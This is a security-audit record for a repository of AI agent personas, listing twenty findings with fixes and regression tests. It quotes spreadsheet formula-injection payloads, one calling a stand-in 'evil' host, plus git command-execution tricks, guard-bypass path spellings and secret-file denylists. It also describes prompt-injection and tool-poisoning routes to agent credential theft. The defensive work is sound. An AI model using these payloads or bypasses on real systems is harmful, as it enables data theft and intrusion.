# Security Hardening — 2026-07 Audit

This document records the vulnerabilities found in a repository-wide security
audit, the fix applied for each, and — most importantly — **the pattern that
stops the class from recurring** plus the regression test that locks it in.

It complements [`SECURITY.md`](./SECURITY.md) (the policy + architecture
overview). Read that for the overall threat model; read this for the specific
findings and how each is prevented going forward.

> **Scope note.** The codebase was already well-hardened before this audit:
> SQL is parameterized, `run_command` is opt-in and `shell=False`, git URLs go
> through `validate_git_url`, secrets are redacted on output, YAML uses
> `safe_load`, and TLS verification is never disabled. No SQL injection, unsafe
> deserialization, `eval`/`exec`/`pickle`, or classic command injection was
> found. These are residual, mostly medium/low findings.

---

## Operational action required (not fixable in code)

**Revoke three credentials.** Each was committed, pushed, and later scrubbed from
the working tree, so each **remains in git history**. Scrubbing a secret from
the tree does not invalidate it: if it was ever pushed, it is compromised.

| Credential | Where it was committed | Revoke at |
|---|---|---|
| Composio consumer key (`ck_…`) | `config/config.yaml`, the `composio` MCP server's `x-consumer-api-key` header (2026-06-21) | the Composio dashboard |
| Mistral API key (`H9hh…`) | `default/config.yaml`, the `api_key` of the model provider and of the `mistral-code208` custom provider (2026-06-20) | the Mistral console, API keys |
| Kaggle API token (`KGAT…`) | `scripts/family-status.sh`, `KAGGLE_API_TOKEN` (2026-07-25, commit `130d5492`) | Kaggle, Settings → API |

Earlier revisions of this section, `.gitleaks.toml` and
`security/SECURITY_FIXES_PLAN.md` called the first two a "Stripe" key and a
"Twilio" token. The headers and config keys they sit under show they are
Composio and Mistral keys. This section and `.gitleaks.toml` also quoted the
Mistral key in full. It is now shortened to its first four characters
everywhere in the tree.

- **Action:** revoke all three at their providers. This is the only real fix.
- `.gitleaks.toml` no longer allowlists any value, so gitleaks flags these if
  they are ever committed again. The scheduled full-history scan in
  `secret-scan.yml` is kept green by `.gitleaksignore`. That file lists the
  exact historical fingerprints (commit, file, rule, line) of these hits and of
  19 false positives. A fingerprint matches one historical line only, so any
  new commit carrying the same value still fails the scan.
- History was **not** rewritten. Purging the values with `git filter-repo`/BFG
  is a separate and riskier operation: it breaks every existing clone. Decide
  on it explicitly, and revoke first either way.

**Rotate (or delete) `GH_PAT_FOR_ACTIONS`.** Until finding 17 was fixed, the
nightly `continuous-security.yml` agent held this token in its environment and
every command it ran inherited it, alongside an allow-list that included
`python` and `uv`. Nothing in the repository uses it any more.

- **Action:** revoke it, then delete the repository secret. If something
  outside this repo still needs it, replace it with a fine-grained,
  single-repository token with an expiry.

---

## Findings, fixes, and prevention

### 1. CSV / DDE formula injection in memory export
- **Where:** `personas/sakthai/sakthai/memory/store.py` — `snapshot_to_csv`.
- **Risk:** fact/observation values are attacker-influenceable (any ingested
  document, captured lead, or conversation can `learn` a value). Written
  verbatim to a CSV cell, a value like `=cmd|'/c calc'!A1` or
  `=HYPERLINK("http://evil/?"&A1,"x")` executes when the export is opened in
  Excel / LibreOffice / Google Sheets.
- **Fix:** `_csv_safe()` prefixes a single quote to any string cell beginning
  with `=`, `+`, `-`, `@`, tab, or CR.
- **Prevention pattern:** never write untrusted strings directly into a
  spreadsheet cell — neutralize formula-trigger prefixes at the serialization
  boundary. (JSONL export is unaffected; only spreadsheet formats need this.)
- **Regression test:** `tests/test_memory_store.py::test_snapshot_to_csv_neutralizes_formula_injection`.

### 2. External MCP servers inherited every host secret
- **Where:** `personas/sakthai/sakthai/mcp/client.py` — `StdioMCPClient.start`.
- **Risk:** the spawned child got `{**os.environ, **spec_env}`, i.e. the full
  parent environment (`ANTHROPIC_API_KEY`, `OPENAI_API_KEY`,
  `TELEGRAM_BOT_TOKEN`, `HF_TOKEN`, cloud creds). A single compromised or
  curious third-party MCP server could harvest all of them.
- **Fix:** `_child_env()` builds the child environment from a minimal
  passthrough allow-list (`PATH`, `HOME`, locale, temp dir, Windows essentials)
  merged with the server spec's explicit `env`. `SAKTHAI_MCP_ENV_PASSTHROUGH=all`
  restores the old behavior for anyone who truly needs it.
- **Prevention pattern:** spawn subprocesses with least-privilege environments —
  pass what the child needs, not the whole environment. Default deny.
- **Regression test:** `tests/test_mcp_client.py::test_child_env_excludes_host_secrets`.

### 3. SSRF + cleartext bearer/data in HTTP memory sync
- **Where:** `personas/sakthai/sakthai/memory/sync.py` — `sync_memory_via_http`.
- **Risk:** only the URL scheme was checked. The full memory snapshot plus an
  `Authorization: Bearer <key>` header were POSTed to any host, over plain
  `http://`, following redirects — usable to hit cloud metadata
  (`169.254.169.254`) or internal services, or to leak the token in cleartext.
- **Fix:** `_assert_safe_sync_endpoint()` resolves the host and rejects
  private / loopback / link-local / non-global addresses, and requires `https`
  when a token is present; a no-redirect opener (`_NoRedirect`) blocks 3xx
  bounces to internal hosts.
- **Prevention pattern:** for any server-side outbound request to a
  user/config-supplied URL, validate the *resolved IP* (not just the string),
  block redirects or re-validate after each hop, and require TLS for secrets.
- **Regression tests:** `tests/test_memory_sync.py` —
  `test_rejects_private_ip_endpoint`, `test_rejects_loopback_endpoint`,
  `test_rejects_http_when_sending_token`, `test_redirects_are_blocked`.

### 4. `read_file` could read secret files under the working directory
- **Where:** `personas/sakthai/sakthai/agent/tools.py` — `_resolve_and_validate_path`.
- **Risk:** path traversal / symlink escape was already correctly blocked, but
  `cwd` is an auto-trusted read root, so `./.env`, `./id_rsa`, `./.git/config`,
  `./credentials.json` were readable by the model — an exfiltration source.
- **Fix:** `_is_sensitive_read_target()` rejects known secret basenames /
  suffixes (`.env*`, `id_rsa`, `*.pem`, `*.key`, `credentials.json`, `.netrc`,
  `.aws/credentials`, `.ssh/…`, `.git/config`, …) regardless of root, so it
  holds even for direct handler callers or a custom guardrail policy.
- **Prevention pattern:** defense-in-depth — enforce the sensitive-file denylist
  in the resolver itself, not only in a separate guardrail layer.
- **Regression tests:** `tests/test_tools.py::test_read_file_blocks_sensitive_names_even_in_cwd`,
  `::test_read_file_blocks_dot_ssh_directory`.

### 5. Inner-CLI argument smuggling (sandbox + Telegram workflow)
- **Where:** `personas/sakthai/sakthai/sandbox.py`,
  `personas/sakthai/sakthai/telegram/workflow_executor.py`.
- **Risk:** free-form task text was placed as a positional in the child
  `python -m sakthai run` argv with no `--` guard, so a value starting with `-`
  could be parsed as an option by the inner CLI.
- **Fix:** the task text is now the final argv element, after a `--` separator.
- **Prevention pattern:** always place untrusted positionals after `--` when
  building an argv for another CLI (the repo already does this in `giturl.py`
  and `extensions/install.py`).
- **Regression tests:** `tests/test_sandbox.py::test_run_in_sandbox_task_is_guarded_by_double_dash`,
  `tests/test_telegram_workflow_executor.py::test_workflow_command_uses_current_interpreter`.

### 6. `run_command` had no per-program allow-list
- **Where:** `personas/sakthai/sakthai/agent/tools.py` — `_run_command`.
- **Risk:** `SAKTHAI_SHELL_ALLOW` was a boolean gate; once set, any binary on
  `PATH` could run with any arguments.
- **Fix:** the gate now doubles as an allow-list. `SAKTHAI_SHELL_ALLOW=1`
  (or `true`/`all`/`*`) keeps the legacy "any program" behavior; any other
  value is an `os.pathsep`-separated list of permitted program names, and only
  those may run. Used by `continuous-security.yml`
  (`SAKTHAI_SHELL_ALLOW="ruff:bandit:mypy:pytest"`; see finding 17 for why
  `python`, `python3`, `uv` and `git` were later dropped).
- **Prevention pattern:** prefer an explicit allow-list over an on/off switch
  for powerful capabilities.
- **Regression tests:** `tests/test_tools.py::test_run_command_allowlist_permits_named_program`,
  `::test_run_command_allowlist_blocks_other_programs`.

### 7. Sandbox network posture
- **Where:** `personas/sakthai/sakthai/sandbox.py`.
- **Risk:** the sandbox mounts `memory.db` read-write, injects API keys, sets
  `SAKTHAI_SHELL_ALLOW=1`, and had unrestricted egress — so a prompt-injected
  "sandboxed" task could exfiltrate the DB or keys.
- **Fix:** `SAKTHAI_SANDBOX_NETWORK` (e.g. `none`) adds a `docker --network`
  restriction. The default stays open because the sandbox must reach the model
  provider; offline/local-model users can now cut egress.
- **Prevention pattern:** make isolation configurable and document the residual
  trade-off rather than implying isolation the sandbox does not provide.
- **Regression tests:** `tests/test_sandbox.py::test_run_in_sandbox_no_network_flag_by_default`,
  `::test_run_in_sandbox_restricts_network_when_opted_in`.

### 8. External MCP tool metadata was injected unsanitized (tool poisoning)
- **Where:** `personas/sakthai/sakthai/mcp/client.py` — `as_tools`.
- **Risk:** a hostile external MCP server could smuggle prompt-injection through
  a tool `description`, or register an unsafe/overlong tool `name`.
- **Fix:** remote tool names are validated against `^[A-Za-z0-9_.-]{1,64}$`
  (others skipped), and descriptions are truncated and prefixed with an
  `[external MCP tool … — description is untrusted]` label before reaching the
  model prompt.
- **Prevention pattern:** treat all remote-advertised metadata as untrusted
  content; label and bound it before it enters a prompt.
- **Regression tests:** `tests/test_mcp_client.py::test_as_tools_skips_unsafe_tool_name`,
  `::test_as_tools_labels_and_truncates_untrusted_description`.

### 9. Unauthenticated web API could bind off-loopback
- **Where:** `personas/sakthai/sakthai/web/server.py` — `serve`.
- **Risk:** `/api/*` has no auth and returns personal memory; `serve(host=…)`
  accepted `0.0.0.0`, silently publishing memory to the network.
- **Fix:** a non-loopback bind is refused unless
  `SAKTHAI_WEB_ALLOW_PUBLIC=1` explicitly acknowledges the exposure.
- **Prevention pattern:** unauthenticated services default to loopback; require
  an explicit opt-in (and real auth) before any wider bind.
- **Regression tests:** `tests/test_web_server.py::test_serve_refuses_non_loopback_without_ack`,
  `::test_serve_allows_non_loopback_when_acknowledged`.

### 10. `HEAD` bypassed web API authentication entirely
- **Where:** `personas/sakthai/sakthai/web/server.py` — `_Handler`.
- **Risk:** `_Handler` overrode `do_GET` but inherited `do_HEAD` from
  `SimpleHTTPRequestHandler`, so the bearer-token gate never ran for `HEAD`.
  An unauthenticated caller got `200` plus `Content-Length`, `Content-Type` and
  `Last-Modified` for any file under the static root, and `404` for anything
  absent — enough to enumerate the tree and size its contents by verb alone.
  The inherited method also skipped the static-root containment check that
  `do_GET` applies before delegating.
- **Fix:** `do_HEAD` is now explicit and runs the same gates in the same order
  as `do_GET` — public `/health`, then the token check, then containment. The
  JSON endpoints answer `405` (they are GET-only), and every HEAD response is
  headers only (`_send_json` grew a `send_body` flag). The auth block and the
  containment check were extracted into `_reject_unauthenticated` and
  `_static_path_allowed` so the two verbs cannot drift apart again.
- **Prevention pattern:** when subclassing a handler that ships its own verb
  methods, enumerate every `do_*` the base class defines — an authentication
  check placed in one verb's handler is not a check on the resource. Share the
  gate between verbs rather than copying it.
- **Regression tests:** `tests/test_web_auth.py::test_head_static_requires_token`,
  `::test_head_does_not_leak_file_existence`, `::test_head_api_requires_token`,
  `::test_head_health_is_public`, `::test_head_static_allowed_with_token`,
  `::test_head_api_is_method_not_allowed_with_token`,
  `::test_head_rejects_traversal_with_token`,
  `::test_head_response_carries_no_body`.

### 11. The dependency audit never saw the `evals` dependency group
- **Where:** `.github/workflows/dependency-audit.yml` — the export step.
- **Risk:** the workflow exported with `uv export --all-extras`. Extras are
  `[project.optional-dependencies]`; the `evals` group is PEP 735
  `[dependency-groups]`, and **uv does not export a group unless asked**. So
  `lm-eval` and its ~270 transitive dependencies — everything `run-evals.yml`
  installs — were never audited. The export was 202 lines; the real closure is
  468. Three packages sat in `uv.lock` with published advisories while the
  workflow reported *"No known vulnerabilities found"*: `accelerate` 1.14.0
  (PYSEC-2026-3804, path traversal via sharded-checkpoint `weight_map`
  entries), `nltk` 3.10.3 (PYSEC-2026-3740 / GHSA-8mgp-746c-j5xp) and
  `sqlitedict` 2.1.0 (PYSEC-2026-1939 / CVE-2024-35515). Scorecard's OSV check
  reads `uv.lock` wholesale and had been reporting all of them.
- **Fix:** added `--all-groups` to the export. `accelerate` upgraded to 1.15.0,
  which clears its advisory. `nltk` and `sqlitedict` have **no fixed release** —
  the newest version on PyPI is the last affected one in each case — so they
  were first `--ignore-vuln` entries carrying the advisory ID, the affected
  range and the reachability argument.
- **Follow-up (2026-10-09):** both are now out of `uv.lock` altogether, and the
  ignores are gone. lm-eval lists `rouge-score` (which pulls in `nltk`) and
  `sqlitedict` as hard dependencies, but its core imports neither: they are
  used only by a few bundled ROUGE/nltk tasks and by `CachingLM` behind
  `--use_cache`, none of which `run-evals.yml` runs. `[tool.uv]
  override-dependencies` in `pyproject.toml` gives both a marker that
  contradicts `requires-python` (`python_version < '3'`), which uv resolves to
  nothing. A made-up platform marker such as `sys_platform == 'never'` does
  not work: uv keeps the package for that hypothetical platform, so it stays in
  the lock and in every scanner's view.
- **Prevention pattern:** a green audit proves nothing until you have checked
  *what it scanned*. Assert the size of the dependency set, not just the exit
  code, and re-check whenever a new extra or group is added. An ignore entry is
  a dated risk acceptance with a named ID, never a way to quiet a red build.
- **Regression tests:** verified by hand rather than in pytest, since the gate
  is the workflow itself: auditing the pre-fix lock with the same two ignore
  flags still exits **1** on `accelerate`, proving the ignores do not mask
  anything else; the post-fix lock exits **0**.

### 12. Workflow tokens granted `contents: write` to every job
- **Where:** `auto-dependency-update.yml`, `continuous-security.yml`,
  `daily-pr-review.yml`, `daily-workspace-status.yml`.
- **Risk:** each declared `contents: write` (and mostly `pull-requests: write`)
  at the **top level**, so the grant applied to every job in the file —
  including any job added later, which inherits write access nobody reviewed.
  Scorecard scores a top-level write grant 0 for this reason.
- **Fix:** top level dropped to `contents: read`; the write scopes moved onto
  the single job in each file that needs them, with a comment naming what each
  is for. Effective permissions for today's jobs are unchanged.
- **Prevention pattern:** grant a write scope on the job that uses it, never on
  the workflow. `branch-cleanup.yml` and `code-scanning-cleanup.yml` were
  already built this way and needed no change.
- **Regression tests:** none — CI has no workflow-permission linter. Verified
  by parsing each file and diffing effective per-job permissions before/after.

### 13. The test suite wrote to real persona memory databases
- **Where:** `tests/conftest.py`, `tests/test_agent_coordinator.py`,
  `agent/security_hardening.py` (`AuditLogger`).
- **Risk:** isolation was opt-in. `tests/test_agent_coordinator.py` called
  `run_persona_task("sakking", …)` with no `HOME` patch, so a run created
  `~/.sakthai/sakking/memory.db` and `~/.sakthai/saksee/memory.db` — the exact
  paths `infra/vm-agents/sakthai-agent-run.sh` gives those personas on the VM.
  The suite opened them and ran `_migrate_schema()`'s `ALTER TABLE` under
  `BEGIN IMMEDIATE`, taking a **write lock on a production database**.
  Migrations are additive so nothing was destroyed, but nothing stopped a
  future test inserting rows. `AuditLogger` leaked the same way for a different
  reason: the module-level `_audit_logger` singleton baked
  `sakthai_home() / "audit.log"` in at **import** time, before any fixture
  could redirect it, so it appended to the invoking user's real log.
- **Fix:** an autouse `_isolate_home` fixture pointing `HOME`, `USERPROFILE`
  and `SAKTHAI_HOME` at a per-test temp directory, and `AuditLogger.log_file`
  became a property resolved on use rather than at construction.
  `SAKTHAI_HOME` alone could not have fixed this:
  `config.persona_memory_db_path()` resolves from `Path.home()` deliberately
  independent of it.
- **Prevention pattern:** a module-level singleton that captures a path or an
  environment snapshot at import time is unreachable by configuration —
  resolve on use. Make isolation autouse rather than opt-in, so a new test is
  sandboxed by default instead of by remembering.
- **Regression tests:** `tests/test_home_isolation.py` — three tests asserting
  `Path.home()` and `config.persona_memory_db_path()` both land in the sandbox,
  and that no run leaves a persona shard under the real `~/.sakthai`.

---

### 14. Non-ASCII credentials crashed the web API instead of being rejected
- **Where:** `personas/sakthai/sakthai/web/server.py` — `_is_authenticated`,
  `end_headers`.
- **Risk:** all three credential channels compared with
  `secrets.compare_digest` on `str` operands, which raises `TypeError` when
  either side carries a non-ASCII character. Every one of those operands is
  remote-controlled: `?token=%C3%A9` (query, after `unquote`), an
  `Authorization: Bearer` header with a high byte (request headers decode as
  latin-1), or the same in a cookie. Any unauthenticated caller could therefore
  raise an unhandled exception out of the handler, tearing the connection down
  with no response rather than answering `401`. `end_headers` carried a fourth
  copy of the comparison, on the path that runs for *every* response.
- **Fix:** a single `_token_matches` helper compares the UTF-8 encodings —
  constant-time as before, but total over any input — and all four call sites
  route through it.
- **Prevention pattern:** `hmac.compare_digest` is only total over `bytes`.
  Encode before comparing anything an attacker supplies, and give a comparison
  used by more than one call site one named home so the next channel added
  cannot reintroduce the raw form.
- **Regression tests:** `tests/test_web_auth.py::test_non_ascii_credentials_are_rejected_not_crashed`
  (query, lone high byte, bearer header, cookie),
  `::test_server_still_serves_after_non_ascii_credential`,
  `::test_token_matches_is_total_over_non_ascii`.

### 15. Absolute critical-root paths were matched case-sensitively
- **Where:** `personas/sakthai/sakthai/agent/guardrails.py` —
  `_is_sensitive_path`.
- **Risk:** every other comparison in the guard folds case, and the *relative*
  critical-root check folded too (`ETC/hosts` was blocked), but the final
  absolute check compared exactly. So `/ETC/hosts`, `/VAR/log/auth.log` and
  `/PROC/self/environ` were allowed while their lowercase spellings were
  denied — and on a case-insensitive filesystem (macOS by default, Windows)
  those name the very same files. `/PROC/self/environ` reads the agent's own
  environment, API keys included. Paths whose basename is independently
  sensitive (`/ETC/passwd`) were still caught, which is what kept this narrow.
- **Fix:** the absolute check case-folds before comparing against
  `_CRITICAL_ROOTS`; the wildcard prefix check folds too.
- **Prevention pattern:** when a guard documents case-insensitive matching,
  every comparison in it must fold — a single exact comparison on the last
  branch is the whole bypass.
- **Regression tests:** `tests/test_guardrails_normalization.py::test_critical_roots_match_case_insensitively`,
  with `::test_ordinary_paths_stay_allowed` as the false-positive control.

### 16. Windows path separators defeated the sensitive-path guard
- **Where:** `personas/sakthai/sakthai/agent/guardrails.py` —
  `_is_sensitive_path`, `_is_local_make_dir`, `_block_dangerous_shell_commands`.
- **Risk:** two separate holes let a backslash-separated path through a guard
  that documents matching "across separators". First, components were split on
  `os.sep` only — `/` on this interpreter — so `home\.ssh\id_rsa` collapsed
  into one component and neither the `.ssh` directory check nor the `id_rsa`
  basename check could see it. Second, a parser differential: the shell
  scanner tokenises with `shlex.split` in POSIX mode, which consumes
  backslashes as escapes, so `cat C:\Users\me\.aws\credentials` arrived as
  `C:Usersme.awscredentials` — unrecognisable as a path — while cmd.exe and
  PowerShell would read the real file.
- **Fix:** `_split_path_components` splits on both separators regardless of
  host OS, and the shell scanner re-checks with `shlex.split(..., posix=False)`
  when (and only when) the command contains a backslash, so backslash-free
  commands keep their existing behaviour exactly.
- **Prevention pattern:** a guard that inspects a string the shell will parse
  differently is only as good as the agreement between the two parsers. Match
  the consumer's tokenisation, or check both.
- **Regression tests:** `tests/test_guardrails_normalization.py::test_windows_separators_are_split`,
  `tests/test_guardrails_sentinel_bypasses.py::TestShellTokenizerParserDifferential`
  (blocked, separator parity, and the backslash-free no-op control).

### 17. The nightly agent could hand a push token to the commands it ran
- **Where:** `.github/workflows/continuous-security.yml`;
  `personas/sakthai/sakthai/agent/tools.py` — `_run_command`, `_command_env`.
- **Risk:** the nightly security agent ran with
  `GITHUB_TOKEN: ${{ secrets.GH_PAT_FOR_ACTIONS }}`, `contents: write` and
  `pull-requests: write`, and an allow-list of
  `ruff:bandit:mypy:pytest:uv:git:python:python3`. `run_command` passed no
  `env=`, so every child inherited the PAT and `ANTHROPIC_API_KEY`. `python -c`
  and `uv run` execute arbitrary code by design, and `git -c core.pager=<cmd>`
  or `git -c alias.x='!<cmd>'` do the same, so a prompt injection in anything
  the agent read (a file, a tool result) was one tool call away from sending
  either secret off the runner. The write scopes served a patching stage that
  was never built.
- **Fix:** the job is read-only (`contents: read`, no PAT); the allow-list is
  `ruff:bandit:mypy:pytest`; and `run_command` now builds its child's
  environment with `_command_env()`, which drops every variable whose
  `_`-separated name segments include `TOKEN`, `SECRET`, `PASSWORD`, `PASSWD`,
  `KEY`, `APIKEY`, `PAT`, `CREDENTIAL` or `CREDENTIALS`. Segment matching
  keeps `PATH` and `SSH_AUTH_SOCK`.
- **Limits:** the environment filter is defense in depth, not a sandbox. A
  child that does get arbitrary code execution can still read its parent's
  `/proc/<ppid>/environ`, which is why the allow-list cut is the primary fix.
  A local user who allows `gh` or `huggingface-cli` through `run_command` now
  has to authenticate those tools by other means than `GH_TOKEN`/`HF_TOKEN`.
- **Prevention pattern:** an autonomous agent gets the least privilege its
  task needs: read-only tokens, no interpreters on the allow-list, and no
  credentials in the environment of anything it launches. Treat "can run
  program X" as "can do anything X's flags allow".
- **Regression tests:** `tests/test_tools.py::test_run_command_withholds_credential_env_vars`,
  `::test_run_command_keeps_ordinary_env_vars`.

### 18. Persona configs ran floating npm packages and pre-approved dangerous commands
- **Where:** `personas/*/config/mcp.json`, `personas/*/config/config.yaml`;
  `tests/test_cli.py::test_run_persona_uses_persona_store_and_soul`.
- **Risk:** `sakthai run --persona X` launches the stdio MCP servers in that
  persona's `mcp.json`. SakKing, SakSee and SakSit launched them as
  `npx -y @playwright/mcp@latest`, `chrome-devtools-mcp@latest` and an
  unversioned `@llmindset/mcp-hfspace`: whatever was published last, installed
  and run on every launch, with no review. One compromised release would have
  run on every persona at once. A unit test ran `run --persona sakking` without
  `--no-mcp`, so CI did the same on every push. Five personas also listed
  `npx -y @huggingface/mcp-server`, a package that does not exist on npm; it
  failed on every launch. Separately, Hermes writes an "always allow" answer
  into `command_allowlist`, and an entry there skips the approval prompt for
  that command category for good. SakThai pre-approved `recursive delete` and
  `stop/restart system service`. SakSee pre-approved those plus
  `stop/restart hermes gateway` and `script execution via -e/-c flag`. SakSit
  pre-approved `script execution via -e/-c flag`. That last one is
  `python -c`, the class finding 17 removed from the nightly agent.
- **Fix:** every `npx` server is pinned to an exact version
  (`@playwright/mcp@0.0.83`, `chrome-devtools-mcp@1.10.1`,
  `@llmindset/mcp-hfspace@0.5.4`). The non-existent `huggingface` entries are
  removed. All three `command_allowlist`s are emptied, so those commands ask
  again. The test passes `--no-mcp`. Run under an `npx` shim that logs each
  call, the full suite now makes none; before the fix it made four.
- **Parity:** SakJules and SakTan shipped a model-only `config.yaml`, so they
  ran on Hermes's defaults. They now carry the same fail-closed `security`,
  manual `approvals` and empty `command_allowlist` blocks as the other four.
  Three SOULs (SakKing, SakThai, SakTan) had no security rules at all, and the
  SOUL is the system prompt each persona runs with. All six now end with one
  identical `## Security Rules` section: keep secrets out of output, treat
  content as data, wait for Beer on irreversible actions, never work around a
  guardrail, install nothing at runtime.
- **Limits:** a pinned version is only as good as the release it names, so a
  bump is a reviewed change, not an automatic one. Dependabot does not read
  these files. SOUL rules steer the model, but they do not enforce anything;
  the guardrails do. With `tirith_fail_open: false`, a host without `tirith`
  on `PATH` blocks the guarded actions instead of allowing them.
- **Prevention pattern:** runtime config is code. Pin what it installs,
  pre-approve nothing destructive, and let a test hold every persona to it,
  because the runtime edits these files itself.
- **Regression tests:** `tests/test_persona_security_config.py` checks all six
  personas. Each `npx` server must be version-pinned and `command_allowlist`
  must be empty. The `security` block must be present and fail closed, and
  approvals stay manual. Remote MCP headers may hold only `${VAR}` references,
  not literal credentials.
  `tests/test_soul_consistency.py::test_soul_carries_the_shared_security_rules`
  checks that all six SOULs carry the same Security Rules.


### 19. Five security checks no test could fail
- **Where:** `telegram/bot.py` (`_is_authorized`), `web/server.py`
  (`_token_matches`, `_is_authenticated`), `agent/guardrails.py`
  (`_is_sensitive_path`).
- **Risk:** sixteen hand-written mutants were run against the security seams,
  each against the test files that own it. Five survived, so each of these
  regressions would have shipped with CI green:
  - **T1:** the Telegram bots answer any Telegram user. The bots are public,
    and their handles are listed in `docs/SOUL.md`.
  - **T2:** the bots answer everyone when the allowlist is empty.
  - **M5:** web auth accepts any token that matches the first 8 characters.
  - **M6:** web auth lets every request in when no token is configured.
  - **M3:** `_is_sensitive_path` stops splitting on commas, so
    `--mount src=/etc,dst=/x` passes.

  M3, M5 and M6 were first reported in
  [`test-coverage-audit-2026-09-01.md`](./audits/test-coverage-audit-2026-09-01.md)
  and were still alive. Every Telegram test sent its message as the one
  allowlisted user. The only wrong-token test differed from the real token in
  its first character.
- **Fix:** tests only, since the code was correct.
  - The Telegram tests send from an unlisted user and from an empty allowlist
    to all eight gated handlers. They check that the user gets the refusal and
    that the agent never runs.
  - The web tests send five near-miss tokens over the header, query and cookie
    channels: last character changed, truncated, an 8-character prefix,
    extended by one, case changed. They also check that an unconfigured token
    lets nothing in, an empty credential included.
  - The guardrail tests check `docker --mount` comma specs.

  All five mutants are now killed. The other eleven were already killed:
  public bind, any auth scheme, MCP child env, `run_command` env filter and its
  `KEY`/`PAT` segments, `read_file` roots, MCP tool-name validation and
  description labelling, and git `ext::` and leading-dash rejection.
- **Prevention pattern:** for every security check, write the test that would
  fail if the check were deleted: an attacker-shaped input, not only the happy
  path. Coverage cannot show this: a line can be covered and still have no
  test that fails when it changes. `telegram/bot.py` is not measured at all.
- **Regression tests:** `tests/test_telegram_bot.py::test_unauthorized_user_gets_only_the_refusal`,
  `tests/test_web_auth.py::test_near_miss_token_is_rejected`,
  `::test_unconfigured_token_fails_closed`,
  `tests/test_guardrails_normalization.py::test_comma_separated_mount_spec_is_sensitive`.

### 20. The VM bundle wrote every bot token world-readable
- **Where:** `scripts/setup_vm_telegram_agents.py`, `infra/vm-agents/README.md`.
- **Risk:** the script builds the deployment bundle for all six Telegram bots.
  It wrote `common.env` (the OpenAI key) and the six `<agent>.env` files (the
  bot tokens) with `write_text`. Under the usual `022` umask that is `0644`
  inside a `0755` directory, readable by every local user, and the README's
  `cp` step carried that mode into `~/.config/`. The script also required all
  seven secrets as command-line flags, which show up in `ps` and shell history.
  The README said it prompted for them; it did not.
- **Fix:** both secret files and the `config/` directory are created owner-only
  (`0600` and `0700`), and a re-run tightens a file left world-readable by an
  older run. Each secret now comes from its flag, else its environment variable
  (`OPENAI_API_KEY`, `<AGENT>_TELEGRAM_BOT_TOKEN`), else a hidden `getpass`
  prompt. A missing secret, or one with no terminal to prompt on, exits with a
  clear message. The README example passes no secrets, and the copy step uses
  `install -m 600`.
- **Prevention pattern:** a file that holds a secret is created with its final
  mode, not `chmod`ed after the fact. Secrets travel by environment or prompt,
  never by argv.
- **Regression tests:** `tests/test_setup_vm_telegram_agents.py::test_env_files_holding_secrets_are_owner_only`,
  `::test_rerun_tightens_a_world_readable_env_file`,
  `::test_secret_prefers_flag_then_environment_then_prompt`,
  `::test_missing_secret_exits_cleanly`,
  `::test_parser_does_not_require_secrets_on_the_command_line`.

## CI / supply-chain hardening

| Finding | Fix | Prevention |
|---|---|---|
| Third-party Actions pinned to mutable tags | Pinned to commit SHAs with `# vX` comments (gitleaks, setup-uv, codecov, sonarcloud, security-devops, slack, download-artifact, create-pull-request) | Dependabot's `github-actions` ecosystem bumps SHAs; keep third-party `uses:` SHA-pinned. First-party `actions/*` may stay on tags. |
| Dependency auto-merge via PAT | `auto-dependency-update.yml` now opens a **draft** PR labeled `needs-human-review`; auto-merge language removed | A passing test suite is not sufficient to merge a dependency bump — a person reviews the diff/changelog. |
| `trust_remote_code=True` in evals | Set to `False` in `run-evals.yml` (the evaluated models use standard architectures) | Never execute remote Hub model code in CI where secrets (`HF_TOKEN`) are present; pin `revision=<sha>` if remote code is ever truly required. |
| Over-broad gitleaks allowlist | `tests` rule anchored to `(^|/)tests/`; real-credential value entries removed | Allowlist by narrow path/regex, never by hiding real secret values. Rotate, don't allowlist. |
| `continuous-security.yml` with `SAKTHAI_SHELL_ALLOW=1` | Scoped to a program allow-list; setup-uv SHA-pinned. **Correction:** an earlier version of this table described a root-level copy of this file as dormant because it wasn't under `.github/workflows/` — that was true of the root copy in isolation, but an identical copy was *also* present under `.github/workflows/continuous-security.yml` the whole time, so the workflow was actually live. The misleading root-level duplicate has been removed; the real one (under `.github/workflows/`) also had its `--with-skills` argument fixed (it referenced a skill name that never resolved, so the scan ran nightly without any security-skill guidance loaded — see the workflow file's own comments) | Least-privilege tokens and shell scope for autonomous CI agents; confirm a workflow's *actual* runtime behavior (does it fire, does `--with-skills` resolve) rather than trusting a comment about its status. |
| Fail-open security defaults in persona `config.yaml` | `tirith_fail_open: false`, `allow_lazy_installs: false` across the four personas that had them | Security guards fail **closed**; do not install packages at runtime. |

---

## Preventing regressions

- The CI pipeline (`.github/workflows/ci.yml`) runs ruff, `mypy --strict`,
  bandit, and the hermetic pytest suite on every PR — the coverage floor is
  **97%**, so each fix above ships with a locking test.
- `secret-scan.yml` (gitleaks) and `dependency-audit.yml` (pip-audit) guard
  secrets and known-vulnerable dependencies.
- When adding a tool or an outbound request, follow the patterns above:
  least-privilege env, resolved-IP SSRF checks, `--` before positionals,
  allow-lists over on/off gates, and untrusted-content labeling.
